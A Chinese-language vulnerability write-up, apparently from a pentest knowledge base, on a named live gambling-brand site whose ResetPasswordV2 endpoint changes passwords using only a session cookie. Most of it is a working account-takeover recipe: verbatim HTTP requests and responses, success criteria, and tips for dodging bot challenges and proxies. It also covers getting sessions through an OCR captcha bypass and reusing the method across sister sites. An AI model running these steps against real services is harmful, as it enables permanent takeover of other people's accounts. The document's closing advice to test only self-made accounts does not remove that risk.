# MemberSite /api/AccountStrict/ResetPasswordV2：仅凭会话即改密（缺再认证）

**实例**：`https://www.12bangkok.com`（MemberSite 系品牌站，`x-site-id: 101`）
**归类**：auth-validate control（再认证缺失）→ 会话泄露升级为永久账户接管，critical

## 1. 原理与适用面

`POST /api/AccountStrict/ResetPasswordV2` 的模型只有 `newPassword` 一个字段：

```
resetPassword: G.mutation({query: G => { let { newPassword: U } = G;
  return { url: "AccountStrict/ResetPasswordV2", method:"POST",
           data: { newPassword: ez.from(U).toString("base64") } } }})
```

同文件里的另一条改密链则带旧口令：

```
setChangePassword: ... url:"Account/ChangePasswordV2",
  data: { oldPassword: ee.from(U).toString("base64"),
          newPassword: ee.from(K).toString("base64") }
```

即：**同一应用两个改密入口，一个有 oldPassword，一个没有**。服务端对 ResetPasswordV2 的授权边界退化为「有没有 `.EA` 会话」，不校验旧口令、OTP、邮箱验证或任何第二因子。后果是单向不可逆：验证者改完口令后，真实机主无法登录（错误文案引导联系客服），而验证者手持新会话。

适用面：MemberSite / 同模板品牌站的 `/api/AccountStrict/*`（ASP.NET Core 风格路由 + `errorCode` 信封 + `x-site-id` 多站分发 + PerimeterX `errorCode:114` 挑战门）。换品牌站时只改 Host 与 `x-site-id`，路径与控制方法不变。

## 2. 前置条件

1. **一个有效会话**：`Cookie: .EA.Public=<JWT>; .EA.Private=<86 字符 base64url>`。
   - 可自助获取：`/api/Site/SignupV2/1` 的 `captchaType=0` 数字图形码分支 + ddddocr 匿名建号（见 kb `membersite-signupv2-captchatype0-numbercaptcha-ocr-register`）。
   - 或任何会话泄露途径（日志/Referer/共享设备 Cookie 残留）。
2. **信道**：`curl --noproxy '*'` / `requests trust_env=False` 直连，或经本机裸 TCP 代理。平台 mitm 录制代理对本类目标常不可用且会改写响应 → 假阴性。
3. **节奏**：串行 ≥2.3s/请求，每条带唯一 `cb=<random>` 破坏缓存。
4. **头**：`x-site-id: 101`、`Content-Type: application/json`。

## 3. 五步复现（逐字请求/响应）

### 步 0 · 基线：端点在 114 挑战门内（匿名不可达）

```http
POST /api/AccountStrict/GetCustProfile?cb=a1 HTTP/2
Host: <brand-host>
x-site-id: 101
Content-Type: application/json

{}
```

```
401 / 196B
{"errorCode":114,"message":"Challenge Default Error"}
x-auth-error: true
```

→ 证明下面的成功不是「无鉴权的公开接口」。

### 步 1 · 模型探测：body 走正常模型绑定，不是被忽略的垃圾请求

```http
POST /api/AccountStrict/ResetPasswordV2?cb=b2 HTTP/2
Host: <brand-host>
Cookie: .EA.Public=<JWT>; .EA.Private=<BASE64URL>
x-site-id: 101
Content-Type: application/json

{"newPassword": false}
```

```
200 / 275B
{"errorCode":1,"message":"Invalid Request.",
 "rawMessage":"The JSON value could not be converted to System.String. Path: $.newPassword"}
```

`{}` → `200 / 192B`，`errorCode 1`，`rawMessage: "The NewPassword field is required."`

→ 只要求 newPassword；**没有任何 OTP/邮箱/oldPassword 字段被要求**。

### 步 2 · 核心：仅凭会话 + 新口令改密

```http
POST /api/AccountStrict/ResetPasswordV2?cb=c3 HTTP/2
Host: <brand-host>
Cookie: .EA.Public=<JWT>; .EA.Private=<BASE64URL>
x-site-id: 101
Content-Type: application/json

{"newPassword": "<base64(newpwd)>"}
```

```
200 / 233B
{"errorCodePrefix":"me","errorCode":0,
 "message":"รีเซ็ตรหัสผ่านของคุณสำเร็จแล้ว!","args":null}
```

`errorCode 0` = 重置成功（泰文：您的密码已重置成功）。

### 步 3 · 正判据：新口令在全新会话里登录成功并签发会话

```http
POST /api/Site/SignInV2?cb=d4 HTTP/2
Host: <brand-host>
x-site-id: 101
Content-Type: application/json

{"userName":"<self-account>","userpwd":"<base64(newpwd)>"}
```

```
200 / 154B
{"data":null,"errorCode":0,"message":""}
Set-Cookie: .EA.Public=...; .EA.Private=...
```

### 步 4 · 负判据：旧口令失效

```http
POST /api/Site/SignInV2?cb=e5   {"userName":"<self-account>","userpwd":"<base64(oldpwd)>"}
```

```
200 / 354B
{"errorCode":1104,
 "message":"Login failed. 1 failed attempts.\nYour account will be locked after 15 failed attempts.",
 "data":{"loginErrorCount":1}}
```

→ 口令被真实替换（不是假成功）。再补一发从未提交过的随机口令，同样 1104、count 递增，作为负控制。

### 步 5 · 对照组：同应用的 ChangePasswordV2 有再认证

```http
POST /api/Account/ChangePasswordV2?cb=f6 HTTP/2
Cookie: .EA.Public=<JWT>; .EA.Private=<BASE64URL>
x-site-id: 101
Content-Type: application/json

{"oldPassword":"<base64(WrongOld!123)>","newPassword":"<base64(newpwd)>"}
```

```
200 / 238B  {"errorCode":5,"message":"รหัสผ่านเก่าไม่ถูกต้อง!"}   ← 旧密码不正确
```

省略 oldPassword → `200/192B errorCode 1 "The OldPassword field is required."`
`{"oldPassword":false,"newPassword":false}` → `275B errorCode 1` 类型错。

→ 该入口有再认证；服务端**具备**旧口令校验能力，ResetPasswordV2 是遗漏/拼接不当，不是产品设计取舍。

## 4. 判据（缺一不可）

| # | 判据 | 期望 |
|---|------|------|
| 1 | 匿名打同控制器 | 401 / 196B / `errorCode 114` |
| 2 | `{"newPassword": false}` | 275B / `errorCode 1` / System.String 类型错 |
| 3 | 只带会话 + 新口令 | 233B / `errorCode 0` / 重置成功 |
| 4 | 新口令无 Cookie 登录 | `errorCode 0` + 下发新 `.EA` 会话 |
| 5 | 旧口令登录 | `errorCode 1104`（口令被替换） |
| 6 | 对照 ChangePasswordV2 | 错 oldPassword → `errorCode 5` |

只做到第 3 步不能定论——errorCode 0 可能是假成功。

## 5. 常见失败原因（假阴性）

1. **base64 不一致**：前端契约要求 `newPassword` 与登录的 `userpwd` **都**是 base64。一端传明文、另一端传 base64 会得 1104，被误读成「假成功」。这是本条最容易踩的坑。
2. **走录制/改写代理**：落 114、空包或 TLS 失败。必须直连。
3. **缺 `x-site-id` 或值不对**：会话落到别的品牌站，表现为 401/114 或 `errorCode 1104`。
4. **Cookie 不完整**：`.EA.Private` 需完整 86 字符 base64url；只带 `.EA.Public` 会被当匿名。
5. **Content-Type 非 application/json / body 为空**：`errorCode 1` 必填字段错误，别误判为「不需要鉴权」。
6. **并非所有 MemberSite 部署都开这条**：先按步 1 的模型探测确认真实存在该 Action（`404` = 该站没有；`405`/`allow: POST` = 路由存在但方法不对，见 kb `membersite-get-405-404-route-existence-oracle-before-114-gat`）。

## 6. 影响与定级

- 单请求、无交互、不可逆：持会话者一步把账户永久据为己有（口令被改、原主无法登录），并立刻可签发新会话。
- 会话获取路径在本任务已实证存在（SignupV2 验证码分支绕过自助建号、共享设备 Cookie 残留等），因此该端点把「会话泄露」从有限期风险升格为永久账户接管。
- 定 critical：授权边界仅「是否有会话」，缺的正是再认证这一环。

## 7. 证伪条件

出现任一即不成立：① errorCode 0 是假成功（新口令登录不上）——已实测登录 errorCode 0 且下发 Set-Cookie；② 旧口令仍可登录——已实测 1104；③ 实际要求 OTP/邮箱而因 body 缺字段被绕过——已实测补 newPassword 即成功、无任何 OTP 字段；④ 该接口只允许未登录态——本轮是在持 `.EA` 会话的已登录态下成功的。

## 8. 复现后的收尾建议

只操自建账号；验证完立即把口令改回原值（用同一接口即可），避免影响真实环境与后续对照。